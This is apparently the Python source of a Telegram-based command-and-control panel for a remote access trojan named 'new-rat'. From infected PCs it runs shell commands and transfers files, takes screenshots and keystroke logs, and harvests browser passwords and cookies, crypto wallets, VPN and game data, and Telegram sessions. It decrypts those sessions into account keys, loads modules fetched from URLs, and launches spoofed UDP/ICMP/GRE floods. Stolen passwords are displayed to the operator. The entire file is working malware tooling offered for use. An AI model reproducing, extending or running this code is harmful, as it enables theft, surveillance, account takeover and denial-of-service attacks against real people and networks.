"""Telegram-бот: список ПК, задачи, история, сборка."""
import asyncio
import base64
import struct
import tempfile
import zipfile
from pathlib import Path
import html
import json
import time

from aiogram import Bot as TG, F, Router
from aiogram.filters import Command, CommandStart
from aiogram.types import BufferedInputFile, InlineKeyboardButton, InlineKeyboardMarkup, Message, CallbackQuery

from . import builder, config, modules, store, tdata

PAGE = 8
# Активный ПК и ожидаемый ввод оператора (одна сессия-оператор).
ACTIVE: dict[str, str | None] = {"agent": None, "mode": None}
_ACTIVE_FILE = config.DATA_DIR / "active.json"


def _load_active() -> None:
    try:
        ACTIVE["agent"] = json.loads(_ACTIVE_FILE.read_text()).get("agent") or None
    except (OSError, ValueError):
        pass


def _save_active() -> None:
    try:
        _ACTIVE_FILE.write_text(json.dumps({"agent": ACTIVE["agent"]}))
    except OSError:
        pass


_load_active()
# Ожидаемый файл модуля: {"name", "version"}.
MOD_WAIT: dict[str, str | None] = {"name": None, "version": None, "kind": None}
# Последний полученный tdata.zip (или распакованный tdata) для разбора.
LAST_TDATA: dict = {}
RESTORE_WAIT: dict = {}


def short(s: str, n: int = 30) -> str:
    return s if len(s) <= n else s[: n - 1] + "…"


def human_age(ts: int) -> str:
    delta = int(time.time()) - ts
    if delta < 60:
        return f"{delta}с"
    if delta < 3600:
        return f"{delta // 60}м"
    if delta < 86400:
        return f"{delta // 3600}ч"
    return f"{delta // 86400}д"


def mark(last_seen: int) -> str:
    return "🟢" if store.is_online(last_seen) else "⚪"


class _DocTarget:
    """Обёртка «сообщения» для show_result/show_shot в контексте harvest."""

    def __init__(self, tg, chat_id: int):
        self.tg = tg
        self.chat_id = chat_id

    async def answer(self, text: str, **kw):
        await self.tg.send_message(self.chat_id, text, **kw)

    async def answer_document(self, f, **kw):
        await self.tg.send_document(self.chat_id, f, **kw)


def btn(text: str, data: str) -> InlineKeyboardButton:
    return InlineKeyboardButton(text=text, callback_data=data)


class Bot:
    """Панель управления ПК и сборка агента."""

    def __init__(self, tg: TG):
        self.tg = tg

    # ---------- клавиатуры ----------

    def menu(self) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(inline_keyboard=[
            [btn("🖥 Список ПК", "list:0"), btn("⭐ Помеченные", "flagged:0")],
            [btn("📊 Статус", "status_cb")],
            [btn("📦 Собрать агент", "build"), btn("🗃 Добыча", "loot_all")],
            [btn("🧩 Модули", "mods_all")],
        ])

    def agents_kb(self, rows, page: int, total: int) -> InlineKeyboardMarkup:
        kb = [[btn(f"{mark(r['last_seen'])}{'⭐' if r['flag'] else ''} {short(r['hostname'])} · {short(r['username'], 18)} · {r['id']}", f"pc:{r['id']}")]
              for r in rows]
        nav = []
        if page > 0:
            nav.append(btn("←", f"list:{page - 1}"))
        if (page + 1) * PAGE < total:
            nav.append(btn("→", f"list:{page + 1}"))
        nav.append(btn("⬅ Меню", "menu"))
        kb.append(nav)
        return InlineKeyboardMarkup(inline_keyboard=kb)

    def agent_kb(self, aid: str) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(inline_keyboard=[
            [btn("💻 Shell", f"sh:{aid}"), btn("ℹ️ Инфо", f"info:{aid}")],
            [btn("📂 Файлы", f"files:{aid}"), btn("🏮 Процессы", f"procs:{aid}")],
            [btn("📦 Сбор данных", f"gather:{aid}"), btn("🖥 Система", f"sys:{aid}")],
            [btn("📜 История", f"hist:{aid}"), btn("🧾 События", f"events:{aid}")],
        ])

    def files_kb(self, aid: str) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(inline_keyboard=[
            [btn("🏠 PWD", f"pwd:{aid}"), btn("📂 LS", f"path:{aid}")],
            [btn("⬇️ Скачать", f"dl:{aid}"), btn("⬆️ Загрузить", f"ul:{aid}")],
            [btn("🔎 Поиск", f"find:{aid}"), btn("📄 Документы", f"docs:{aid}")],
            [btn("⬅️ Назад", f"pc:{aid}"), btn("📋 Буфер", f"clipget:{aid}")],
        ])

    def gather_kb(self, aid: str) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(inline_keyboard=[
            [btn("🗝 Браузеры", f"browsers:{aid}"), btn("🔑 Креды", f"creds:{aid}")],
            [btn("📨 TG", f"steal:{aid}"), btn("🪙 Кошельки", f"wallets:{aid}")],
            [btn("🎮 Игры", f"games:{aid}"), btn("🛡 VPN", f"vpn:{aid}")],
            [btn("📦 Всё", f"harvest:{aid}"), btn("🗃 Добыча", f"loot:{aid}")],
            [btn("⬅️ Назад", f"pc:{aid}")],
        ])

    def sys_kb(self, aid: str) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(inline_keyboard=[
            [btn("⌨️ Клавиши", f"keys:{aid}"), btn("🧠 Слова", f"stem:{aid}")],
            [btn("🔌 Сети", f"netstat:{aid}"), btn("⚙️ kill PID", f"kill:{aid}")],
            [btn("📸 Скрин", f"shot:{aid}"), btn("🖥 Железо", f"hw:{aid}")],
            [btn("📝 Заметка", f"note:{aid}"), btn("🧭 Профиль", f"profile:{aid}")],
            [btn("😴 Сон", f"sleep:{aid}"), btn("🔌 Питание", f"power:{aid}")],
            [btn("♻️ Конфиг", f"reload:{aid}"), btn("⬆️ Обновить", f"update:{aid}")],
            [btn("⬆️ Обновить с GitHub", f"ghupd:{aid}")],
            [btn("🔁 Переустановить", f"install:{aid}"), btn("📦 Модули", f"mods:{aid}")],
            [btn("🩺 Самодиагностика", f"selftest:{aid}"), btn("⏯ Автопочинка", f"autofix:{aid}")],
            [btn("▶️ Запуск модуля", f"run:{aid}"), btn("💬 Сообщение", f"msgbox:{aid}")],
            [btn("🌐 Открыть URL", f"open:{aid}"), btn("📋 В буфер", f"clipset:{aid}")],
            [btn("⬅️ Назад", f"pc:{aid}")],
        ])

    # ---------- служебное ----------

    async def notify_new_agent(self, chat_id: int, agent) -> None:
        await self.tg.send_message(
            chat_id,
            "🆕 <b>Новый ПК</b>\n"
            f"<code>{html.escape(agent['id'])}</code>\n"
            f"{html.escape(agent['hostname'])} · {html.escape(agent['username'])}\n{html.escape(agent['ip'])}",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("Открыть", f"pc:{agent['id']}")]]),
        )

    def _cid(self, cq: CallbackQuery) -> str:
        return cq.data.split(":", 1)[1]

    async def agent_or_alert(self, cq: CallbackQuery, answered: bool = True):
        agent = await store.get_agent(self._cid(cq))
        if agent is None:
            if answered:
                await self.say(cq, "❔ Нет такого ПК")
            else:
                await cq.answer("Нет такого ПК", show_alert=True)
        else:
            ACTIVE["agent"] = agent["id"]
            ACTIVE["mode"] = None
            _save_active()
        return agent

    async def agent_text(self, agent) -> str:
        note = f"\n📝 {html.escape(agent['note'])}" if agent["note"] else ""
        stale = ""
        if agent["version"] and agent["version"] != config.AGENT_VERSION:
            stale = f"\n⚠️ версия {html.escape(agent['version'])} ≠ {html.escape(config.AGENT_VERSION)} — пересобрать"
        return (
            f"{mark(agent['last_seen'])} <b>{html.escape(agent['hostname'])}</b> @ <code>{agent['id']}</code>\n"
            f"👤 {html.escape(agent['username'])}\n"
            f"💬 {html.escape(short(agent['ip'], 40))}{(' · ' + html.escape(agent['country'])) if agent['country'] else ''} · v{html.escape(agent['version'])}\n"
            f"👁 {human_age(agent['last_seen'])} назад · {agent['country'] or '—'}" + note + stale
        )

    async def say(self, cq: CallbackQuery, text: str, **kw) -> None:
        """Правка сообщения; если исходного нет — шлём новое."""
        if cq.message is not None:
            await cq.message.edit_text(text, **kw)
        else:
            await cq.bot.send_message(cq.from_user.id, text, **kw)

    async def run_task(self, target: Message, agent_id: str, cmd: str, args=None, label: str | None = None) -> bool:
        """Ставит задачу и ждёт до 30 с; True — ответ получен. args: null/str/list/dict."""
        if isinstance(args, (dict, list)):
            raw = json.dumps(args)
        else:
            raw = args
        task_id = await store.enqueue(agent_id, cmd, raw)
        await store.add_event(agent_id, cmd)
        for _ in range(15):
            await asyncio.sleep(2)
            task = await store.get_task(task_id)
            if task and task["status"] in {"done", "error"}:
                await self.show_result(target, task, label)
                return True
        await target.answer(f"⌛ ПК не ответил за 30с (задача {task_id})")
        return False

    async def show_result(self, target: Message, task, label: str | None) -> None:
        head = f"<b>{html.escape(label or task['cmd'])}</b>\n"
        if task["status"] == "error":
            await target.answer(head + "❌ " + html.escape(task["error"] or ""))
            return
        if task["cmd"] in {"screenshot", "steal", "browsers", "wallets", "games", "vpn", "docs"}:
            await self.show_shot(target, task)
            await self._loot_from_task(task)
            return
        await target.answer(head + f"<pre>{html.escape(self.pretty(task['output'])[:3500]) or '(пусто)'}</pre>")

    async def _loot_from_task(self, task) -> None:
        """Краткая сводка добычи в историю (без файлов)."""
        try:
            rows = await store.parts(task["id"])
            meta = json.loads(rows[0]) if rows else {}
        except (ValueError, IndexError):
            return
        kind = {"browsers": "браузеры", "steal": "tdata", "wallets": "кошельки", "games": "games", "vpn": "vpn", "docs": "docs"}.get(task["cmd"])
        if not kind:
            return
        bits = [f"{k}={v}" for k, v in (meta.get("counts") or {}).items()] or [
            f"{k}={meta.get(k)}" for k in ("logins", "cookies", "files") if meta.get(k)]
        await store.add_loot(task["agent_id"], kind, ", ".join(bits) or "пусто")

    async def show_shot(self, target: Message, task) -> None:
        rows = await store.parts(task["id"])
        try:
            meta = json.loads(rows[0]) if rows else {}
            data = base64.b64decode("".join(rows[1:]))
            if meta.get("name", "").endswith("wallets.zip"):
                cnt = meta.get("counts") or {}
                cap = f"🪙 файлов {meta.get('files', 0)}: " + ", ".join(f"{k} {v}" for k, v in cnt.items())
            elif meta.get("name", "").endswith(".json"):
                cap = f"🗝 паролей {meta.get('logins', 0)}, cookie {meta.get('cookies', 0)}, {len(data)} байт"
            elif meta.get("name", "").endswith(".zip"):
                cap = (f"📨 {meta.get('files', '?')} файлов, {len(data)} байт\n"
                       f"{html.escape(short(meta.get('dir', ''), 80))}\n"
                       "пришли zip обратно документом и /tdata [пароль]")
            else:
                cap = f"📸 все мониторы {meta.get('w', '?')}×{meta.get('h', '?')}, {len(data)} байт"
            await target.answer_document(
                BufferedInputFile(data, filename=meta.get("name", "screen.png")),
                caption=cap,
            )
            if task["cmd"] == "browsers":
                try:
                    rows = json.loads(data)
                    lines = [f"{html.escape(x.get('host', ''))}\n  👤 {html.escape(x.get('user', ''))} · 🔑 {html.escape(x.get('pass', ''))}"
                             for x in rows if x.get("kind") == "login"][:15]
                    if lines:
                        await target.answer("<b>Пароли</b>\n" + "\n".join(lines)[:3500])
                except (ValueError, TypeError):
                    pass
        except (ValueError, KeyError, IndexError) as exc:
            await target.answer(f"❌ снимок: {html.escape(str(exc))}")

    @staticmethod
    def pretty(output: str | None) -> str:
        """Разворачивает JSON-вывод агента в текст, где это уместно."""
        text = output or ""
        try:
            parsed = json.loads(text)
        except (ValueError, TypeError):
            return text
        if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) and "pid" in parsed[0]:
            # процессы
            return "\n".join(
                f"{p.get('pid')}  {p.get('name', '')}  {short(p.get('title') or '', 50)}"
                for p in parsed
            )
        if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) and "path" in parsed[0]:
            return "\n".join(f"{f.get('size')}  {f.get('path')}" for f in parsed)
        if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) and "laddr" in parsed[0]:
            # соединения
            return "\n".join(
                f"{c.get('state', '?')}  {c.get('laddr')} → {c.get('raddr')}  pid {c.get('pid')}"
                for c in parsed
            )
        if isinstance(parsed, list):
            return "\n".join(
                x.get("name", "") + ("/" if x.get("dir") else "") if isinstance(x, dict) else str(x)
                for x in parsed
            )
        if isinstance(parsed, dict) and "modules" in parsed:
            rows = parsed["modules"]
            if not rows:
                return "модулей нет"
            return "\n".join(
                f"{m.get('id')}  v{m.get('version')} {m.get('kind', '')}  чанков {m.get('chunks')}/{m.get('size')} Б"
                + ("  ✅" if m.get("saved") else "")
                + (f"  ❌ {m.get('error')}" if m.get("error") else "")
                for m in rows
            )
        if isinstance(parsed, dict) and ("words" in parsed or "secrets" in parsed):
            lines = []
            if (st := parsed.get("log")) and isinstance(st, dict):
                lines.append(("⌨️ активен" if st.get("running") else "⌨️ выключен") + f" · {st.get('bytes', 0)} Б")
            if w := parsed.get("words"):
                lines.append("  ".join(f"{x['word']}×{x['count']}" for x in w[:40]))
            if sec := parsed.get("secrets"):
                lines.append("🔑 " + "\n🔑 ".join(dict.fromkeys(sec))[:2000])
            return "\n".join(lines) or "пусто"
        if isinstance(parsed, dict) and ("admin" in parsed or "raw_socket" in parsed):
            ok = lambda v: "✅" if v else "❌"
            rows = [("права админа", parsed.get("admin")), ("запись APPDATA", parsed.get("appdata_writable")),
                    ("Run-ключ", parsed.get("run_key")), ("подпись", parsed.get("signed")),
                    ("сырой сокет", parsed.get("raw_socket")), ("хук", parsed.get("keyhook")),
                    ("рабочий стол", parsed.get("desktop"))]
            return "\n".join(f"{ok(v)} {name}" for name, v in rows if v is not None) + \
                f"\n{parsed.get('temp_free_mb', '?')} МБ в TEMP\n{html.escape(str(parsed.get('state', '')))}"
        if isinstance(parsed, dict) and "files" in parsed and "env" in parsed:
            lines = []
            for path, vals in (parsed.get("files") or {}).items():
                lines.append(f"<b>{html.escape(short(path, 50))}</b>")
                lines.extend(html.escape(v) for v in vals[:6])
            if env := parsed.get("env"):
                lines.append("<b>env</b>")
                lines.extend(f"{html.escape(k)}={html.escape(v)}" for k, v in env.items())
            return "\n".join(lines) or "пусто"
        if isinstance(parsed, dict) and "hardware" in parsed:
            hw = parsed.get("hardware") or {}
            lines = [f"🧭 <b>{html.escape(str(hw.get('hostname', '?')))}</b> · {html.escape(str(hw.get('username', '')))}",
                     f"RAM {int(hw.get('ram_avail') or 0)//1048576}/{int(hw.get('ram_total') or 0)//1048576} МБ · диски {', '.join(map(str, hw.get('disks') or []))}"]
            if sig := hw.get("signature"):
                lines.append("✍️ подпись: " + ("есть" if sig.get("signed") else "нет"))
            if gpu := hw.get("gpu"):
                lines.append("🎮 " + ", ".join(gpu))
            if pr := parsed.get("processes"):
                lines.append("🏮 " + ", ".join(str(p.get('name')) for p in pr[:25]))
            if cn := parsed.get("connections"):
                lines.append("🔌 " + ", ".join(f"{c.get('laddr')}→{c.get('raddr')}" for c in cn[:15]))
            return "\n".join(lines)
        if isinstance(parsed, dict) and "pps" in parsed:
            if not parsed.get("running", True):
                return "🌊 флуд не идёт"
            return (f"🌊 {parsed.get('target')} {parsed.get('mode')} спуф={parsed.get('spoof')}\n"
                    f"{parsed.get('pps')} pps · {parsed.get('mbps', 0):.1f} Мбит/с · {parsed.get('elapsed')}с · "
                    f"потоков {parsed.get('threads')}")
        if isinstance(parsed, dict) and "tail" in parsed:
            tail = parsed.pop("tail")
            return "\n".join(str(x) for x in parsed.values()) + "\n\n" + tail[-3000:]
        if isinstance(parsed, str):
            return parsed
        return json.dumps(parsed, ensure_ascii=False, indent=2)

    # ---------- обработчики ----------

    async def cmd_start(self, msg: Message) -> None:
        total = await store.count_agents()
        online = sum(1 for a in await store.list_agents(200) if store.is_online(a["last_seen"]))
        await msg.answer(f"🐀 <b>new-rat</b>\n🟢 {online} / {total} ПК · /help", reply_markup=self.menu())

    async def cb_loot_all(self, cq: CallbackQuery) -> None:
        await cq.answer()
        rows = await store.loot(None, 20)
        text = "\n".join(f"{html.escape(r['kind'])}: {html.escape(r['summary'])}" for r in rows) or "пусто"
        await self.say(cq, "<b>Добыча</b>\n" + text[:3800])

    async def cb_mods_all(self, cq: CallbackQuery) -> None:
        await cq.answer()
        rows = await modules.list_modules()
        text = "\n".join(f"<code>{r['module_id']}</code> {html.escape(r['name'])} [{r['kind']}]" for r in rows[:20]) or "модулей нет"
        await self.say(cq, "<b>Модули</b>\n" + text + "\n\n/module <имя> [ver] [kind] + файл")

    async def cb_status(self, cq: CallbackQuery) -> None:
        await cq.answer()
        st = await store.status_counts()
        await self.say(cq, f"📊 ПК {st['online']}/{st['total']} · модулей {st['modules']} · "
                           f"добычи {st['loot']} · задач {st['open_tasks']}")

    async def cmd_cleanup(self, msg: Message) -> None:
        parts = (msg.text or "").split()
        days = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 30
        n = await store.cleanup_offline(days)
        await msg.answer(f"Удалено ПК офлайн >{days} дн.: {n}")

    async def cmd_export(self, msg: Message) -> None:
        rows = await store.all_agents()
        lines = ["id,hostname,username,os,version,ip,last_seen"]
        for r in rows:
            lines.append(",".join('"' + str(r[k]).replace('"', "'") + '"' for k in
                                  ("id", "hostname", "username", "os", "version", "ip", "last_seen")))
        await msg.answer_document(BufferedInputFile(("\n".join(lines)).encode(), filename="agents.csv"))

    async def on_restore(self, msg: Message) -> None:
        if msg.document is None or not (msg.document.file_name or "").endswith(".db"):
            return
        import tempfile, sqlite3
        doc = await self.tg.download(msg.document)
        tmp = tempfile.mktemp(suffix=".db")
        Path(tmp).write_bytes(doc.read())
        try:
            c = sqlite3.connect(tmp)
            tabs = {r[0] for r in c.execute("select name from sqlite_master where type='table'")}
            c.close()
            if not {"agents", "tasks"} <= tabs:
                await msg.answer("❌ не похоже на БД new-rat")
                return
            await store.restore_from(tmp)
            await msg.answer("✅ БД восстановлена")
        except sqlite3.DatabaseError as exc:
            await msg.answer(f"❌ {html.escape(str(exc))}")
        finally:
            Path(tmp).unlink(missing_ok=True)

    async def cmd_restore(self, msg: Message) -> None:
        RESTORE_WAIT["on"] = True
        await msg.answer("📥 Пришли файл <code>.db</code> (из /backup)")

    async def cmd_backup(self, msg: Message) -> None:
        import tempfile
        path = tempfile.mktemp(suffix=".db")
        try:
            await store.backup_to(path)
            data = Path(path).read_bytes()
        finally:
            Path(path).unlink(missing_ok=True)
        await msg.answer_document(BufferedInputFile(data, filename="newrat-backup.db"))

    async def cmd_diag(self, msg: Message) -> None:
        mods = await store.status_counts()
        await msg.answer(
            f"🩺 версия {html.escape(config.AGENT_VERSION)} · публичный {html.escape(config.PUBLIC_URL)}\n"
            f"БД <code>{html.escape(str(config.DB_PATH))}</code> "
            f"{Path(config.DB_PATH).stat().st_size // 1024 if Path(config.DB_PATH).exists() else 0} КиБ\n"
            f"TLС {'вкл' if config.TLS_CERT else 'выкл'} · гаранд {'вкл' if config.GARBLE else 'выкл'} · "
            f"регистраций/мин {config.REG_PER_MIN}\n"
            f"ПК {mods['online']}/{mods['total']}, модулей {mods['modules']}")

    async def cmd_help(self, msg: Message) -> None:
        await msg.answer(
            "<b>Команды</b>\n"
            "/menu /list /find /status /export /cleanup /loot /flagged\n"
            "/module <имя> [ver] [exe|dll|reflect] — затем файл\n"
            "/module_url <url> … · /modules · /mdelete <id>\n"
            "/tdata [пароль] после tdata.zip · /flood <ip> … · /flood_stop\n"
            "/cancel\n\n"
            "Карточка ПК: Файлы / Сбор / Система; заметка с «!» ставит флаг.")

    async def cmd_status(self, msg: Message) -> None:
        st = await store.status_counts()
        stale = await store.stale_count(config.AGENT_VERSION)
        dist = await store.os_dist()
        oline = " · ".join(f"{r['os'] or '?'} {r['n']}" for r in dist[:6])
        await msg.answer(
            f"📊 <b>new-rat</b> v{html.escape(config.AGENT_VERSION)}\n"
            f"ПК: {st['online']} онлайн / {st['total']} всего\n"
            f"модулей {st['modules']} · добычи {st['loot']} · открытых задач {st['open_tasks']}\n"
            f"ОС: {html.escape(oline)}\n"
            + (f"⚠️ устаревших агентов: {stale}\n" if stale else "")
            + "/export — CSV",
            reply_markup=self.menu())

    async def cmd_find(self, msg: Message) -> None:
        parts = (msg.text or "").split(maxsplit=1)
        if len(parts) < 2 or not parts[1].strip():
            await msg.answer("Использование: /find <id|host|user|ip> [online]")
            return
        q = parts[1].strip()
        online = q.endswith(" online")
        if online:
            q = q[:-7].strip()
        rows = await store.find_agents(q, online)
        if not rows:
            await msg.answer("Ничего не найдено")
            return
        lines = [f"{mark(r['last_seen'])}{'⭐' if r['flag'] else ''} <code>{html.escape(r['id'])}</code> "
                 f"{html.escape(r['hostname'])} · {html.escape(r['username'])}" for r in rows]
        await msg.answer(f"<b>Найдено {len(rows)}</b>\n" + "\n".join(lines)[:3800],
                         reply_markup=self.agents_kb(rows[:PAGE], 0, len(rows)))

    async def cmd_list(self, msg: Message) -> None:
        await msg.answer("Выбери ПК", reply_markup=self.agents_kb(await store.list_agents(PAGE), 0, await store.count_agents()))

    # ---------- модули (/module отправкой файла в ответ) ----------

    async def cmd_modules(self, msg: Message) -> None:
        rows = await modules.list_modules()
        if not rows:
            await msg.answer("Модулей нет. Пришли файл под подписью: /module <имя> [ver] [exe|dll]")
            return
        lines = [f"<code>{r['module_id']}</code> {html.escape(r['name'])} v{html.escape(r['version'])} [{html.escape(r['kind'])}] · {r['size']} Б" for r in rows]
        await msg.answer("<b>Модули</b>\n" + "\n".join(lines))

    async def cmd_module(self, msg: Message) -> None:
        parts = (msg.text or "").split()
        MOD_WAIT["name"] = parts[1][:64] if len(parts) > 1 else "module"
        MOD_WAIT["version"] = parts[2][:32] if len(parts) > 2 else "0.1.0"
        MOD_WAIT["kind"] = parts[3].lower() if len(parts) > 3 and parts[3].lower() in {"exe", "dll"} else "exe"
        await msg.answer(
            f"📦 Пришли следующий файл — он станет модулем «{html.escape(MOD_WAIT['name'])}» "
            f"({MOD_WAIT['kind']}). /cancel — отмена."
        )

    async def cmd_module_url(self, msg: Message) -> None:
        parts = (msg.text or "").split()
        if len(parts) < 2 or not parts[1].startswith(("http://", "https://")):
            await msg.answer("Использование: /module_url <http(s)-url> [имя] [ver] [exe|dll|reflect]")
            return
        url = parts[1]
        name = parts[2][:64] if len(parts) > 2 else "module"
        ver = parts[3][:32] if len(parts) > 3 else "0.1.0"
        kind = parts[4] if len(parts) > 4 and parts[4] in {"exe", "dll", "reflect"} else "exe"
        import aiohttp
        async with aiohttp.ClientSession() as sess:
            try:
                async with sess.get(url, timeout=aiohttp.ClientTimeout(total=60)) as resp:
                    if resp.status != 200:
                        await msg.answer(f"❌ HTTP {resp.status}")
                        return
                    limit = 32 << 20
                    chunks = []
                    size = 0
                    while True:
                        chunk = await resp.content.read(1 << 20)
                        if not chunk:
                            break
                        size += len(chunk)
                        if size > limit:
                            break
                        chunks.append(chunk)
                    if size > limit:
                        await msg.answer("❌ больше 32 МиБ")
                        return
                    blob = b"".join(chunks)
            except aiohttp.ClientError as exc:
                await msg.answer(f"❌ {html.escape(str(exc))}")
                return
        try:
            man = await modules.store_module(name, blob, ver, kind)
        except modules.ModuleError as exc:
            await msg.answer(f"❌ {html.escape(str(exc))}")
            return
        await msg.answer(f"📦 <code>{man['module_id']}</code> · [{kind}] · {len(blob)} Б")

    async def cmd_loot(self, msg: Message) -> None:
        q = (msg.text or "").split(maxsplit=1)
        q = q[1].strip() if len(q) > 1 else ""
        if q.startswith("kind:"):
            rows = await store.loot_kind(q[5:].strip())
        else:
            rows = await (store.loot_search(q) if q else store.loot(None, 20))
        if not rows:
            await msg.answer("Добычи ещё нет")
            return
        lines = [f"{time.strftime('%d.%m %H:%M', time.localtime(r['created_at']))} "
                 f"<code>{html.escape(r['agent_id'][:8])}</code> {html.escape(r['kind'])}: "
                 f"{html.escape(r['summary'])}" for r in rows]
        await msg.answer("<b>Собранное</b>\n" + "\n".join(lines)[:3900],
                         reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("📤 Экспорт TXT", "loot_export")]]))

    async def cmd_tdata(self, msg: Message) -> None:
        """Разбор tdata: в ответ на zip-файл Telegram и/или /tdata <пароль>."""
        src = LAST_TDATA.get("path")
        if not src:
            await msg.answer("Сначала пришли tdata.zip (документом) или /tdata без файла после «📨 TG-сессия».")
            return
        passcode = (msg.text or "").split(maxsplit=1)[1:] or [""]
        passcode = passcode[0].strip()
        data = Path(src).read_bytes()
        if data[:2] == b"PK":
            tmp = Path(tempfile.mkdtemp()) / "tdata.zip"
            tmp.write_bytes(data)
            dst = tmp.parent / "tdata"
            with zipfile.ZipFile(tmp) as zf:
                zf.extractall(dst)
            await self._parse_tdata(msg, dst, passcode)
        else:
            await self._parse_tdata(msg, Path(src).parent, passcode)

    async def _parse_tdata(self, msg: Message, tdata_dir: Path, passcode: str) -> None:
        try:
            res = await asyncio.get_event_loop().run_in_executor(None, tdata.unlock, str(tdata_dir), passcode)
        except tdata.TdataError as exc:
            await msg.answer(f"❌ {html.escape(str(exc))}")
            return
        except Exception as exc:  # noqa: BLE001
            await msg.answer(f"❌ {html.escape(str(exc)[:300])}")
            return
        lines = []
        for a in res.accounts:
            lines.append(
                f"<b>#{a.index}</b> user={a.user_id} dc={a.dc_id} "
                f"(ключ {len(a.key_enc)} Б)\n<code>{a.key_enc.hex()}</code>"
            )
        if not lines:
            await msg.answer("аккаунтов не нашлось")
            return
        text = "\n\n".join(lines)[:4000]
        await msg.answer(
            f"📨 аккаунтов {len(lines)}, всего в инфо {res.count}\n{text}\n"
            "…вставь ключ в tdata.book / импорт клиента")
        # артефакт для клиента: ключи + манифест
        manifest = {"accounts": [{"index": a.index, "user_id": a.user_id, "dc": a.dc_id,
                                  "key": a.key_enc.hex()} for a in res.accounts],
                    "source": LAST_TDATA.get("path", "")}
        bn = json.dumps(manifest, ensure_ascii=False, indent=2).encode()
        await msg.answer_document(BufferedInputFile(bn, filename="tdata_keys.json"))
        note = "\n".join(f"{a.index} {a.key_enc.hex()}" for a in res.accounts).encode()
        await msg.answer_document(BufferedInputFile(note, filename="tdata_keys.txt"))

    async def cmd_flood(self, msg: Message) -> None:
        parts = (msg.text or "").split(maxsplit=1)
        if len(parts) < 2:
            await msg.answer("Использование: /flood <IP> [порт] [udp|icmp|gre] [сек] [spoof] [потоков]")
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Сначала открой ПК: /menu")
            return
        await self.run_task(msg, agent_id, "flood", parts[1], label=f"🌊 {parts[1][:60]}")

    async def cmd_flood_stop(self, msg: Message) -> None:
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Сначала открой ПК: /menu")
            return
        await self.run_task(msg, agent_id, "flood_stop", label="🛑 стоп флуда")

    async def cmd_cancel(self, msg: Message) -> None:
        MOD_WAIT["name"] = None
        MOD_WAIT["kind"] = None
        await msg.answer("Отменено")

    async def cmd_mdelete(self, msg: Message) -> None:
        parts = (msg.text or "").split()
        if len(parts) < 2:
            await msg.answer("Использование: /mdelete <module_id>")
            return
        ok = await modules.delete_module(parts[1])
        await msg.answer("Удалён" if ok else "Нет такого модуля")

    async def cb_menu(self, cq: CallbackQuery) -> None:
        await cq.answer()
        ACTIVE["mode"] = None
        await self.say(cq, f"🐀 <b>new-rat</b>\nПК: {await store.count_agents()}", reply_markup=self.menu())

    async def cb_list(self, cq: CallbackQuery) -> None:
        await cq.answer()
        page = int(cq.data.split(":")[1])
        total = await store.count_agents()
        rows = await store.list_agents(PAGE, page * PAGE)
        text = f"🖥 <b>ПК {page * PAGE + 1}–{page * PAGE + len(rows)} из {total}</b>" if rows else "🖥 ПК нет"
        await self.say(cq, text, reply_markup=self.agents_kb(rows, page, total))

    async def cb_build(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.say(cq, "📦 Собираю…")
        try:
            data = await builder.build_zip()
        except builder.BuildError as exc:
            await self.say(cq, f"❌ {html.escape(str(exc))}", reply_markup=self.menu())
            return
        await cq.bot.send_document(
            cq.from_user.id,
            BufferedInputFile(data, filename="new-rat-agent.zip"),
            caption=f"Конфиг: {html.escape(config.PUBLIC_URL)}",
        )
        if cq.message is not None:
            await cq.message.delete()

    async def cb_files(self, cq: CallbackQuery) -> None:
        await cq.answer()
        a = await self.agent_or_alert(cq)
        if a:
            await self.say(cq, f"📂 <b>Файлы</b> на {html.escape(a['hostname'])}", reply_markup=self.files_kb(a["id"]))

    async def cb_gather(self, cq: CallbackQuery) -> None:
        await cq.answer()
        a = await self.agent_or_alert(cq)
        if a:
            await self.say(cq, f"📦 <b>Сбор данных</b> с {html.escape(a['hostname'])}", reply_markup=self.gather_kb(a["id"]))

    async def cb_sys(self, cq: CallbackQuery) -> None:
        await cq.answer()
        a = await self.agent_or_alert(cq)
        if a:
            await self.say(cq, f"🖥 <b>Система</b> {html.escape(a['hostname'])}", reply_markup=self.sys_kb(a["id"]))

    async def cb_clipget(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "clip", label="📋 буфер")

    async def cb_pc(self, cq: CallbackQuery) -> None:
        await cq.answer()
        agent = await self.agent_or_alert(cq)
        if agent:
            await self.say(cq, await self.agent_text(agent), reply_markup=self.agent_kb(agent["id"]))

    async def cb_info(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "info")

    async def cb_pwd(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "pwd")

    async def _simple_task(self, cq: CallbackQuery, cmd: str, label: str | None = None) -> None:
        await cq.answer()
        await self.agent_or_alert(cq)
        await self.run_task(cq.message, self._cid(cq), cmd, label=label)

    async def cb_procs(self, cq: CallbackQuery) -> None:
        await self._simple_task(cq, "procs", "🏮 процессы")

    async def cb_netstat(self, cq: CallbackQuery) -> None:
        await self._simple_task(cq, "netstat", "🔌 соединения")

    async def cb_shot(self, cq: CallbackQuery) -> None:
        await self._simple_task(cq, "screenshot", "📸 снимок экрана")

    async def cb_hw(self, cq: CallbackQuery) -> None:
        await self._simple_task(cq, "hw", "🖥 железо")

    async def cb_clean(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "clean", label="🧹 уборка")

    async def cb_autofix(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "autofix", label="⏯ автопочинка")

    async def cb_selftest(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "selftest", label="🩺 самодиагностика")

